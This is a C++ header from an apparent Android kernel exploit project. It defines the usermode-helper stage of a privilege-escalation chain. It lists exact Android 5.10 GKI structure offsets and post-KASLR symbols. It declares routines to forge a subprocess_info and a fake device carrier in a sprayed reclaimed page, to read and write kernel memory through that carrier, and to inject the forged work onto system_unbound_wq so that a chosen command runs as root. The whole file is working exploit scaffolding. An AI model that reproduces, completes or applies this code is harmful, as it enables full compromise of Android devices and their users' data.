#ifndef GHOSTLOCK_SESSION_UMH_STAGE_H
#define GHOSTLOCK_SESSION_UMH_STAGE_H

#include <cstddef>
#include <cstdint>
#include <functional>
#include <span>
#include <string_view>

namespace ghostlock::session::umh {
    /* One kernel family's structure layout, field by field. The extractor fills
 * this from the image's BTF (6.4+) or from the release template where the
 * family has no BTF; the stage never assumes a layout it was not given. The
 * 5.10 GKI values below differ from 6.x in exactly the places Android's KABI
 * reserved words and the workqueue rework moved: work_struct 0x30 vs 0x20,
 * subprocess_info 0x70 vs 0x60, and no plugged/inactive_works/pending_node
 * in pool_workqueue. */
    struct Layout final {
        /* struct work_struct */
        std::uint32_t work_size;
        std::uint32_t work_data;
        std::uint32_t work_entry;
        std::uint32_t work_func;
        /* struct subprocess_info */
        std::uint32_t sub_size;
        std::uint32_t sub_complete;
        std::uint32_t sub_path;
        std::uint32_t sub_argv;
        std::uint32_t sub_envp;
        std::uint32_t sub_wait;
        std::uint32_t sub_retval;
        /* struct miscdevice, overlapped with struct simple_attr because
         * misc_open() puts the miscdevice in file->private_data and
         * simple_attr_read/write() interpret it as struct simple_attr. */
        std::uint32_t misc_minor; /* == sa_get */
        std::uint32_t misc_name;  /* == sa_set */
        std::uint32_t misc_fops;
        std::uint32_t misc_list;
        std::uint32_t misc_nodename; /* == sa_data */
        std::uint32_t misc_mode;     /* == sa_fmt */
        std::uint32_t sa_get;
        std::uint32_t sa_set;
        std::uint32_t sa_data;
        std::uint32_t sa_fmt;
        /* struct file_operations */
        std::uint32_t fops_size;
        std::uint32_t fops_owner;
        std::uint32_t fops_llseek;
        std::uint32_t fops_read;
        std::uint32_t fops_write;
        /* struct workqueue_struct / pool_workqueue / worker_pool */
        std::uint32_t wq_dfl_pwq;
        std::uint32_t pwq_pool;
        std::uint32_t pwq_wq;
        std::uint32_t pwq_work_color;
        std::uint32_t pwq_refcnt;
        std::uint32_t pwq_nr_in_flight;
        std::uint32_t pwq_nr_active;
        std::uint32_t pwq_max_active;
        std::uint32_t pool_worklist;
        std::uint32_t pool_nr_idle;
        std::uint32_t pool_nr_running;
        /* struct completion (subprocess_info.complete must be non-NULL:
         * umh_complete() kfree()s the info when it is NULL). */
        std::uint32_t comp_done;
        std::uint32_t comp_task_list; /* completion.wait.task_list */
    };

    /* Android 5.10 GKI, read from the diting's 5.10.236 DWARF.  The KABI words
     * are why work_struct is 0x30 and subprocess_info 0x70 here. */
    inline constexpr Layout kLayout5_10{
            .work_size = 0x30,
            .work_data = 0x00,
            .work_entry = 0x08,
            .work_func = 0x18,
            .sub_size = 0x70,
            .sub_complete = 0x30,
            .sub_path = 0x38,
            .sub_argv = 0x40,
            .sub_envp = 0x48,
            .sub_wait = 0x50,
            .sub_retval = 0x54,
            .misc_minor = 0x00,
            .misc_name = 0x08,
            .misc_fops = 0x10,
            .misc_list = 0x18,
            .misc_nodename = 0x40,
            .misc_mode = 0x48,
            .sa_get = 0x00,
            .sa_set = 0x08,
            .sa_data = 0x40,
            .sa_fmt = 0x48,
            .fops_size = 0x120,
            .fops_owner = 0x00,
            .fops_llseek = 0x08,
            .fops_read = 0x10,
            .fops_write = 0x18,
            .wq_dfl_pwq = 0xb0,
            .pwq_pool = 0x00,
            .pwq_wq = 0x08,
            .pwq_work_color = 0x10,
            .pwq_refcnt = 0x18,
            .pwq_nr_in_flight = 0x1c,
            .pwq_nr_active = 0x58,
            .pwq_max_active = 0x5c,
            .pool_worklist = 0x20,
            .pool_nr_idle = 0x34,
            .pool_nr_running = 0x340,
            .comp_done = 0x00,
            .comp_task_list = 0x10,
    };

    /* Runtime addresses of the image symbols the stage needs. Each is the
     * post-KASLR image VA; the profile/extractor supplies the offset and the
     * session adds the slide. */
    struct Symbols final {
        std::uintptr_t misc_list = 0;
        std::uintptr_t uinput_misc = 0;
        std::uintptr_t simple_attr_read = 0;
        std::uintptr_t simple_attr_write = 0;
        std::uintptr_t debugfs_u64_get = 0;
        std::uintptr_t debugfs_u64_set = 0;
        std::uintptr_t default_llseek = 0;
        std::uintptr_t system_unbound_wq = 0;
        std::uintptr_t call_usermodehelper_exec_work = 0;
        std::uint32_t uinput_minor = 223;
    };

    /* Where the static objects live inside the reclaimed payload page. All
     * offsets are relative to payload_base (the same coordinate the route's
     * payload offsets use). The planner must keep every object inside the
     * page and away from the route's own fake lock/waiter/task. */
    struct PagePlan final {
        std::uint32_t controller = 0;
        std::uint32_t data = 0;
        std::uint32_t fops = 0;
        std::uint32_t fmt = 0;
        std::uint32_t sub = 0;
        std::uint32_t argv = 0;
        std::uint32_t envp = 0;
        std::uint32_t strings = 0;
        std::uint32_t strings_capacity = 0;
        std::uint32_t completion = 0;
    };

    /* The command the kernel's usermode helper executes. argv[0] is usually
     * the same string as path. */
    struct Command final {
        std::string_view path;
        std::span<const std::string_view> argv;
        std::span<const std::string_view> envp;
    };

    /* Kernel VAs of the objects forge_page placed. */
    struct Forged final {
        std::uintptr_t controller = 0;
        std::uintptr_t data = 0;
        std::uintptr_t controller_list = 0;
        std::uintptr_t data_list = 0;
        std::uintptr_t fops = 0;
        std::uintptr_t fmt = 0;
        std::uintptr_t sub = 0;
        std::uintptr_t path = 0;
        std::uintptr_t argv = 0;
        std::uintptr_t envp = 0;
        std::uintptr_t completion = 0;
    };

    /* Seed the carrier and the subprocess_info skeleton into the page that the
     * spray will reclaim. Pure: it only writes `page` and returns the VAs.
     * Returns false when the plan overlaps, overflows the page, or cannot hold
     * the command strings; nothing is partially written in that case beyond
     * the caller's already-owned buffer. */
    [[nodiscard]] bool forge_page(std::span<std::byte> page,
                                  std::uintptr_t payload_base,
                                  const Layout &layout, const Symbols &symbols,
                                  const PagePlan &plan, const Command &command,
                                  Forged &out) noexcept;

    /* Kernel read/write as the carrier fd provides it. */
    class Io {
    public:
        virtual ~Io() = default;

        [[nodiscard]] virtual bool read64(std::uintptr_t address,
                                          std::uint64_t &value) = 0;
        [[nodiscard]] virtual bool write64(std::uintptr_t address,
                                           std::uint64_t value) = 0;

        /* 32-bit fields share an 8-byte carrier word; these are read-modify-
         * write so the neighbouring field survives. */
        [[nodiscard]] bool read32(std::uintptr_t address, std::uint32_t &value);
        [[nodiscard]] bool write32(std::uintptr_t address, std::uint32_t value);
        [[nodiscard]] bool write_bytes(std::uintptr_t address,
                                       std::span<const std::byte> data);
    };

    enum class InjectStatus : std::uint8_t {
        Ok = 0,
        BadTopology = 1,
        PoolBusy = 2,
        IoError = 3,
    };

    struct InjectResult final {
        InjectStatus status = InjectStatus::IoError;
        std::uintptr_t work = 0;
        bool woke = false;
    };

    /* Queue the forged subprocess_info on system_unbound_wq and wake a worker.
     *
     * Mirrors the 5.10 queue path exactly: pwq->nr_in_flight[color]++,
     * pwq->nr_active++ (the worklist must have room), work.data = pwq |
     * PENDING | PWQ | color << 4, list_add_tail into pool->worklist,
     * pwq->refcnt++ (insert_work's get_pwq), then the caller's wake. The
     * pool's worklist must be empty: a busy pool may be processing a real work
     * and a forged tail insert there is needless exposure, so the caller
     * retries instead. */
    [[nodiscard]] InjectResult inject(Io &io, const Layout &layout,
                                      const Symbols &symbols,
                                      const Forged &forged,
                                      const std::function<bool()> &wake) noexcept;
} // namespace ghostlock::session::umh

#endif // GHOSTLOCK_SESSION_UMH_STAGE_H
